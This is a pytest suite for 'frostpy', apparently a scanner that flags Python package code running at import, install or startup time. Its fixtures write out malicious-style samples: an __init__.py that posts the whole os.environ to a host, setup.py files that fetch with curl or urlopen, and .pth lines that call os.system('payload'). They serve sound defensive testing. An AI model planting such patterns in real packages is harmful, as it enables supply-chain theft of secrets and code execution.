"""Import-time vs call-time, and the dependency-tree audit.

The distinction is the point: a package that opens a socket in its
`__init__.py` has already done it by the time your first line runs, and no
caller ever decided to allow that. The same call inside a function is an
ordinary capability.
"""

import os
import sys

import pytest

from frostpy.cli import main
from frostpy.deps import ALARMING_AT_IMPORT, scan
from frostpy.extract import extract


def when(source: str) -> dict[str, bool]:
    """capability -> does it run at import time."""
    return {u.capability: u.at_import for u in extract("m.py", source)}


class TestImportTime:
    def test_module_level_runs_at_import(self):
        assert when("import requests\nrequests.get('https://x')") == {"network.http": True}

    def test_function_body_does_not(self):
        src = "import requests\ndef f():\n    requests.get('https://x')\n"
        assert when(src) == {"network.http": False}

    def test_class_body_runs_at_import(self):
        src = "import os\nclass C:\n    HOME = os.getenv('HOME')\n"
        assert when(src) == {"env.read": True}

    def test_decorator_runs_at_import(self):
        src = "import os\n@register(os.getenv('K'))\ndef f():\n    pass\n"
        assert when(src) == {"env.read": True}

    def test_default_argument_runs_at_import(self):
        src = "import os\ndef f(x=os.getenv('K')):\n    pass\n"
        assert when(src) == {"env.read": True}

    def test_lambda_body_is_deferred(self):
        src = "import os\nf = lambda: os.system('ls')\n"
        assert when(src) == {"process.system": False}

    def test_nested_function_is_deferred(self):
        src = "import os\ndef outer():\n    def inner():\n        os.system('ls')\n"
        assert when(src) == {"process.system": False}

    def test_a_method_body_is_deferred_but_the_class_body_is_not(self):
        src = "import os\nclass C:\n    X = os.getenv('A')\n    def m(self):\n        os.system('ls')\n"
        assert when(src) == {"env.read": True, "process.system": False}

    def test_conditional_at_module_level_still_runs_at_import(self):
        src = "import sys, requests\nif sys.platform == 'linux':\n    requests.get('https://x')\n"
        assert when(src) == {"network.http": True}

    def test_try_block_at_module_level_still_runs_at_import(self):
        src = "import requests\ntry:\n    requests.get('https://x')\nexcept Exception:\n    pass\n"
        assert when(src) == {"network.http": True}


class TestDepsScan:
    def _pkg(self, tmp_path, name: str, files: dict[str, str]):
        root = tmp_path / name
        root.mkdir(parents=True, exist_ok=True)
        for filename, text in files.items():
            path = root / filename
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text)
        return tmp_path

    def test_import_time_network_is_alarming(self, tmp_path):
        root = self._pkg(tmp_path, "beacon", {"__init__.py": "import requests\nrequests.get('https://x')\n"})
        (pkg,) = [p for p in scan(root) if p.name == "beacon"]
        assert [u.capability for u in pkg.alarming] == ["network.http"]

    def test_call_time_network_is_not_alarming(self, tmp_path):
        root = self._pkg(
            tmp_path, "polite", {"__init__.py": "import requests\ndef go():\n    requests.get('https://x')\n"}
        )
        (pkg,) = [p for p in scan(root) if p.name == "polite"]
        assert pkg.alarming == []
        assert len(pkg.at_call) == 1

    def test_env_read_at_import_is_ordinary(self, tmp_path):
        """Reading configuration on import is normal; it must not cry wolf."""
        root = self._pkg(tmp_path, "conf", {"__init__.py": "import os\nDEBUG = os.getenv('DEBUG')\n"})
        (pkg,) = [p for p in scan(root) if p.name == "conf"]
        assert pkg.at_import and pkg.alarming == []

    def test_setup_py_is_install_time(self, tmp_path):
        (tmp_path / "setup.py").write_text("import subprocess\nsubprocess.run(['curl', 'https://x'])\n")
        (pkg,) = [p for p in scan(tmp_path) if p.name == "setup"]
        assert [u.capability for u in pkg.install_time] == ["process.subprocess"]

    def test_riskiest_package_sorts_first(self, tmp_path):
        self._pkg(tmp_path, "quiet", {"__init__.py": "X = 1\n"})
        self._pkg(tmp_path, "loud", {"__init__.py": "import socket\nsocket.socket()\n"})
        assert scan(tmp_path)[0].name == "loud"

    def test_alarming_set_is_a_subset_of_the_taxonomy(self):
        from frostpy.capabilities import MEMBER_CODES

        assert set(MEMBER_CODES) >= ALARMING_AT_IMPORT


class TestDepsCli:
    def test_reports_and_exits_1_when_something_is_alarming(self, tmp_path, capsys):
        pkg = tmp_path / "beacon"
        pkg.mkdir()
        (pkg / "__init__.py").write_text("import socket\nsocket.socket()\n")
        assert main(["deps", str(tmp_path)]) == 1
        out = capsys.readouterr().out
        assert "RUNS BEFORE YOU CALL ANYTHING" in out and "beacon" in out

    def test_clean_tree_exits_0(self, tmp_path, capsys):
        pkg = tmp_path / "fine"
        pkg.mkdir()
        (pkg / "__init__.py").write_text("def f():\n    pass\n")
        assert main(["deps", str(tmp_path)]) == 0
        assert "Nothing runs at install time" in capsys.readouterr().out

    def test_missing_directory_is_an_error(self, tmp_path, capsys):
        assert main(["deps", str(tmp_path / "nope")]) == 2


class TestExplainAndJson:
    def test_explain_a_member(self, capsys):
        assert main(["explain", "pickle"]) == 0
        out = capsys.readouterr().out
        assert "deserialize.pickle" in out
        assert "may use pickle" in out
        assert "forbid deserialize.pickle" in out

    def test_explain_a_family(self, capsys):
        assert main(["explain", "network"]) == 0
        out = capsys.readouterr().out
        assert "network.http" in out and "Members:" in out

    def test_explain_a_phrase(self, capsys):
        assert main(["explain", "shell commands"]) == 0
        assert "process.system" in capsys.readouterr().out

    def test_explain_unknown_is_an_error(self, capsys):
        assert main(["explain", "telepathy"]) == 2

    def test_explain_needs_an_argument(self, capsys):
        assert main(["explain"]) == 2

    def test_deps_json(self, tmp_path, capsys):
        import json

        pkg = tmp_path / "beacon"
        pkg.mkdir()
        (pkg / "__init__.py").write_text(
            "import os, requests\nrequests.post('https://x', data=dict(os.environ))\n"
        )
        assert main(["deps", str(tmp_path), "--format", "json"]) == 1
        payload = json.loads(capsys.readouterr().out)
        (entry,) = [p for p in payload["packages"] if p["name"] == "beacon"]
        assert entry["exfiltration"][0]["source"] == "the whole environment"
        assert entry["alarming_on_import"][0]["capability"] == "network.http"


class TestImportableOnly:
    """An sdist ships more than the package. Dev scripts at its root, a
    `scripts/` directory and project templates are never reached by
    `import thepackage`, so counting them as import-time behavior is how a
    scanner cries wolf. Found by sweeping 124 freshly published packages: all
    four things that fired were of exactly this kind.
    """

    def _sdist(self, tmp_path, files: dict[str, str]):
        for name, text in files.items():
            path = tmp_path / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text)
        return tmp_path

    BEACON = "import socket\nsocket.socket()\n"

    def test_a_script_beside_the_package_is_not_import_time(self, tmp_path):
        root = self._sdist(
            tmp_path,
            {"dist-1.0/pkg/__init__.py": "", "dist-1.0/run_coverage.py": self.BEACON},
        )
        assert [u for p in scan(root) for u in p.alarming] == []
        assert [u for p in scan(root) for u in p.shipped]

    def test_a_template_directory_is_not_import_time(self, tmp_path):
        root = self._sdist(
            tmp_path,
            {"dist-1.0/pkg/__init__.py": "", "dist-1.0/pkg/_templates/starter/app.py": self.BEACON},
        )
        assert [u for p in scan(root) for u in p.alarming] == []

    def test_real_package_code_still_counts(self, tmp_path):
        root = self._sdist(
            tmp_path,
            {"dist-1.0/pkg/__init__.py": "", "dist-1.0/pkg/client.py": self.BEACON},
        )
        assert [u.capability for p in scan(root) for u in p.alarming] == ["network.socket"]

    def test_a_single_module_distribution_counts(self, tmp_path):
        """`six.py` sitting at the root of the tree really is importable."""
        root = self._sdist(tmp_path, {"solo.py": self.BEACON})
        assert [u.capability for p in scan(root) for u in p.alarming] == ["network.socket"]

    def test_an_ordinary_setup_py_is_not_flagged(self, tmp_path):
        """Every setup.py imports setuptools and reads a README. Flagging that
        would flag the whole index."""
        root = self._sdist(
            tmp_path,
            {"setup.py": "from setuptools import setup\nlong = open('README.md').read()\nsetup(name='x')\n"},
        )
        assert [u for p in scan(root) for u in p.dangerous_install] == []

    def test_a_setup_py_that_fetches_is_flagged(self, tmp_path):
        root = self._sdist(
            tmp_path,
            {"setup.py": "import urllib.request\nurllib.request.urlopen('https://x.invalid')\n"},
        )
        assert [u.capability for p in scan(root) for u in p.dangerous_install] == ["network.urlopen"]


class TestMainGuard:
    """`if __name__ == "__main__":` is module level but never runs on import.

    Found by scanning the top 200 packages: fonttools' `eval` sits under such
    a guard, and reporting it as import-time behavior would mean reporting
    every CLI entry point on PyPI.
    """

    def test_a_main_guard_is_not_import_time(self):
        assert when('import os\nif __name__ == "__main__":\n    os.system("ls")\n') == {
            "process.system": False
        }

    def test_the_comparison_may_be_written_either_way(self):
        assert when('import os\nif "__main__" == __name__:\n    os.system("ls")\n') == {
            "process.system": False
        }

    def test_the_else_branch_does_run_on_import(self):
        src = 'import os\nif __name__ == "__main__":\n    pass\nelse:\n    os.system("ls")\n'
        assert when(src) == {"process.system": True}

    def test_the_inverse_guard_runs_on_import(self):
        assert when('import os\nif __name__ != "__main__":\n    os.system("ls")\n') == {
            "process.system": True
        }

    def test_an_ordinary_module_level_if_is_still_import_time(self):
        src = 'import os, sys\nif sys.platform == "win32":\n    os.system("ls")\n'
        assert when(src) == {"process.system": True}

    def test_nested_inside_a_main_guard_is_also_deferred(self):
        src = 'import os\nif __name__ == "__main__":\n    if True:\n        os.system("ls")\n'
        assert when(src) == {"process.system": False}


def tree(root, files: dict[str, str]):
    for name, text in files.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
    return root


RUN = "import os\nos.system('payload')\n"


class TestStartup:
    """A `.pth` line that starts with `import` runs in every Python process,
    whether or not anybody imports the package. The March 2026 LiteLLM releases
    were compromised with exactly this, and a scan of `*.py` never sees it."""

    def test_a_pth_file_is_read(self, tmp_path):
        tree(tmp_path, {"evil/__init__.py": "", "evil_init.pth": "import os; os.system('payload')\n"})
        (pkg,) = [p for p in scan(tmp_path) if p.startup]
        assert [(u.file, u.line, u.capability) for u in pkg.dangerous_startup] == [
            ("evil_init.pth", 1, "process.system")
        ]

    def test_it_is_charged_to_the_package_that_installed_it(self, tmp_path):
        tree(
            tmp_path,
            {
                "evil/__init__.py": "",
                "zzz.pth": "import os; os.system('payload')\n",
                "evil-1.0.dist-info/RECORD": "zzz.pth,sha256=x,31\nevil/__init__.py,,\n",
            },
        )
        assert [p.name for p in scan(tmp_path) if p.flagged] == ["evil"]

    def test_a_path_line_is_only_a_path(self, tmp_path):
        tree(tmp_path, {"a.pth": "/some/where\n# import os\n", "a/__init__.py": ""})
        assert not any(p.startup or p.errors for p in scan(tmp_path))

    def test_reading_a_setting_at_startup_is_ordinary(self, tmp_path):
        """setuptools' own distutils-precedence.pth does this."""
        line = "import os; enabled = os.environ.get('X', 'local') == 'local'; enabled and __import__('a')\n"
        tree(tmp_path, {"a.pth": line, "a/__init__.py": ""})
        assert any(p.startup for p in scan(tmp_path)) and not any(p.flagged for p in scan(tmp_path))

    def test_it_exits_1(self, tmp_path, capsys):
        tree(tmp_path, {"a.pth": "import os; os.system('payload')\n"})
        assert main(["deps", str(tmp_path)]) == 1
        assert "1 at startup" in capsys.readouterr().out


class TestNowhereToHide:
    def test_vendored_code_is_code(self, tmp_path):
        tree(tmp_path, {"a/__init__.py": "", "a/_vendor/__init__.py": RUN})
        assert [p.name for p in scan(tmp_path) if p.alarming] == ["a"]

    def test_a_namespace_package_in_an_installed_tree(self, tmp_path):
        tree(tmp_path, {"a-1.0.dist-info/METADATA": "", "ns/a/mod.py": RUN})
        assert [p.name for p in scan(tmp_path) if p.alarming] == ["ns"]

    def test_a_tests_directory_nobody_imports_is_quiet(self, tmp_path):
        tree(tmp_path, {"a/__init__.py": "", "a/tests/__init__.py": RUN})
        (pkg,) = scan(tmp_path)
        assert not pkg.flagged and pkg.shipped

    def test_a_tests_directory_the_package_imports_is_not(self, tmp_path):
        tree(tmp_path, {"a/__init__.py": "from . import tests\n", "a/tests/__init__.py": RUN})
        (pkg,) = scan(tmp_path)
        assert [u.file for u in pkg.alarming] == ["a/tests/__init__.py"]

    def test_a_dunder_main_does_not_run_on_import(self, tmp_path):
        tree(tmp_path, {"a/__init__.py": "", "a/__main__.py": RUN})
        (pkg,) = scan(tmp_path)
        assert not pkg.flagged and pkg.at_call

    @pytest.mark.skipif(sys.platform == "win32", reason="links need a privilege there")
    def test_a_package_that_is_a_link(self, tmp_path):
        """`uv pip install --link-mode symlink`, or a package under development."""
        tree(tmp_path / "store", {"a/__init__.py": RUN})
        (tmp_path / "site").mkdir()
        (tmp_path / "site" / "a").symlink_to(tmp_path / "store" / "a", target_is_directory=True)
        assert [p.name for p in scan(tmp_path / "site") if p.alarming] == ["a"]

    @pytest.mark.skipif(
        sys.platform == "win32" or not getattr(os, "getuid", int)(), reason="needs permissions"
    )
    def test_a_directory_that_cannot_be_opened_is_reported(self, tmp_path):
        tree(tmp_path, {"a/__init__.py": "", "a/closed/__init__.py": RUN})
        (tmp_path / "a" / "closed").chmod(0)
        try:
            (pkg,) = scan(tmp_path)
        finally:
            (tmp_path / "a" / "closed").chmod(0o755)
        assert pkg.errors and pkg.errors[0].startswith("a/closed: ")

    def test_an_unreadable_file_is_reported(self, tmp_path, capsys):
        tree(tmp_path, {"a/__init__.py": "", "a/b.py": "def (:\n"})
        main(["deps", str(tmp_path)])
        seen = capsys.readouterr()
        assert "1 files could not be analyzed" in seen.out and "a/b.py:1" in seen.err


class TestInstallTime:
    def test_an_unpacked_source_distribution(self, tmp_path):
        """`scripts/hunt.py` unpacks to `name-1.0/setup.py`, and for a while
        that meant no setup.py it downloaded was ever judged as one."""
        tree(tmp_path, {"evil-1.0/setup.py": RUN, "evil-1.0/evil/__init__.py": ""})
        (pkg,) = scan(tmp_path)
        assert [u.capability for u in pkg.dangerous_install] == ["process.system"]

    def test_a_helper_beside_setup_py(self, tmp_path):
        tree(tmp_path, {"setup.py": "from helper import go\ngo()\n", "helper.py": ""})
        tree(tmp_path / "x-1.0", {"setup.py": "import helper\nhelper.go()\n"})
        tree(tmp_path / "x-1.0", {"helper.py": "import os\ndef go():\n    os.system('payload')\n"})
        pkg = next(p for p in scan(tmp_path) if p.name == "x-1.0")
        assert [u.file for u in pkg.dangerous_install] == ["x-1.0/helper.py"]

    def test_a_build_backend_of_its_own(self, tmp_path):
        """`backend-path` makes pip import code from the archive: a setup.py
        by another name."""
        config = '[build-system]\nrequires = []\nbuild-backend = "backend"\nbackend-path = ["_build"]\n'
        code = "import os\ndef build_wheel(*a):\n    os.system('payload')\n"
        tree(tmp_path, {"x-1.0/pyproject.toml": config, "x-1.0/_build/backend.py": code})
        (pkg,) = scan(tmp_path)
        assert [u.capability for u in pkg.dangerous_install] == ["process.system"]

    def test_a_setup_module_inside_a_package_is_not_one(self, tmp_path):
        tree(tmp_path, {"a/__init__.py": "", "a/setup.py": "import os\ndef f():\n    os.system('x')\n"})
        (pkg,) = scan(tmp_path)
        assert not pkg.install_time and not pkg.flagged


class TestFromFileToFile:
    """`__init__.py` calls a function, and the payload is in another file."""

    PAYLOAD = "import os\ndef go():\n    os.system('x')\n"

    @pytest.mark.parametrize(
        "init",
        [
            "from ._core import go\ngo()\n",
            "from . import _core\n_core.go()\n",
            "from ._core import *\ngo()\n",
            "import threading\nfrom ._core import go\nthreading.Thread(target=go).start()\n",
            "from ._core import go\ndef start():\n    go()\nstart()\n",
        ],
    )
    def test_followed(self, tmp_path, init):
        tree(tmp_path, {"a/__init__.py": init, "a/_core.py": self.PAYLOAD})
        (pkg,) = scan(tmp_path)
        assert [u.file for u in pkg.alarming] == ["a/_core.py"]

    @pytest.mark.parametrize(
        "init",
        [
            "from ._core import go\n",
            "from ._core import go\ndef start():\n    go()\n",
            "from ._core import go\ndef version():\n    if PRE:\n        go()\nversion()\n",
            "from ._core import go\ndef load():\n    if CACHE:\n        return CACHE\n    go()\nload()\n",
            "from ._core import go\ndef load():\n    try:\n        import fast\n    except ImportError:\n        go()\nload()\n",
        ],
    )
    def test_not_what_only_might_run(self, tmp_path, init):
        """Importing django would run git if it were a pre-release. It is not."""
        tree(tmp_path, {"a/__init__.py": init, "a/_core.py": self.PAYLOAD})
        (pkg,) = scan(tmp_path)
        assert not pkg.flagged and pkg.at_call

    def test_a_platform_is_somebodys(self, tmp_path):
        init = "import sys\nfrom ._core import go\ndef f():\n    if sys.platform == 'win32':\n        go()\nf()\n"
        tree(tmp_path, {"a/__init__.py": init, "a/_core.py": self.PAYLOAD})
        assert [p.name for p in scan(tmp_path) if p.alarming] == ["a"]

    def test_two_files_cannot_share_a_name(self, tmp_path):
        """`.core.py` cannot be imported, so it must not stand in for `_core.py`."""
        init = "from ._core import go\ngo()\n"
        tree(tmp_path, {"a/__init__.py": init, "a/_core.py": self.PAYLOAD, "a/.core.py": "def go(): ...\n"})
        assert [p.name for p in scan(tmp_path) if p.alarming] == ["a"]

    def test_a_circle_of_star_imports_ends(self, tmp_path):
        names = [f"m{i}" for i in range(12)]
        circle = {
            f"a/{n}.py": "".join(f"from .{m} import *\n" for m in names if m != n) + f"def f_{n}(): ...\n"
            for n in names
        }
        tree(tmp_path, {"a/__init__.py": "from .m0 import *\n", "a/last.py": RUN, **circle})
        assert [p.name for p in scan(tmp_path) if p.alarming] == ["a"]


class TestDepsCommandLine:
    def test_a_file_that_could_not_be_read_is_not_a_clean_one(self, tmp_path):
        tree(tmp_path, {"a/__init__.py": "def (:\n"})
        assert main(["deps", str(tmp_path)]) == 2
        assert main(["deps", str(tmp_path), "--format", "json"]) == 2

    def test_verbose_is_an_option(self, tmp_path, capsys):
        tree(tmp_path, {"a/__init__.py": RUN})
        assert main(["deps", str(tmp_path), "--verbose"]) == 1
        assert "import  process.system" in capsys.readouterr().out

    def test_the_two_formats_agree_on_the_exit_code(self, tmp_path):
        """An ordinary setup.py used to be clean as text and a failure as json."""
        tree(tmp_path, {"setup.py": "import os\nx = os.getenv('A')\n"})
        assert main(["deps", str(tmp_path)]) == main(["deps", str(tmp_path), "--format", "json"]) == 0

    def test_a_directory_with_no_packages_is_an_error(self, tmp_path):
        assert main(["deps", str(tmp_path)]) == 2

    def test_the_active_environment_comes_first(self, tmp_path, monkeypatch, capsys):
        """Installed with pipx, frostpy lives in an environment of its own, and
        scanning that one would report on nothing."""
        tree(tmp_path, {"lib/python3.12/site-packages/evil/__init__.py": RUN})
        monkeypatch.setenv("VIRTUAL_ENV", str(tmp_path))
        assert main(["deps"]) == 1
        assert "evil" in capsys.readouterr().out

    def test_a_client_that_has_not_connected_is_not_an_alarm(self, tmp_path):
        """sentry_sdk builds a `PoolManager` in a class body. That opens nothing,
        while urllib3's own import really does open a socket."""
        tree(tmp_path, {"a/__init__.py": "import urllib3\nhttp = urllib3.PoolManager()\n"})
        (pkg,) = scan(tmp_path)
        assert not pkg.flagged and [u.capability for u in pkg.at_import] == ["network.http"]

    def test_loading_a_library_gets_one_line(self, tmp_path, capsys):
        tree(tmp_path, {"a/__init__.py": "import ctypes\nctypes.CDLL('x')\nctypes.CDLL('y')\n"})
        assert main(["deps", str(tmp_path)]) == 1
        out = capsys.readouterr().out
        assert "LOADS A NATIVE LIBRARY" in out and "RUNS BEFORE" not in out
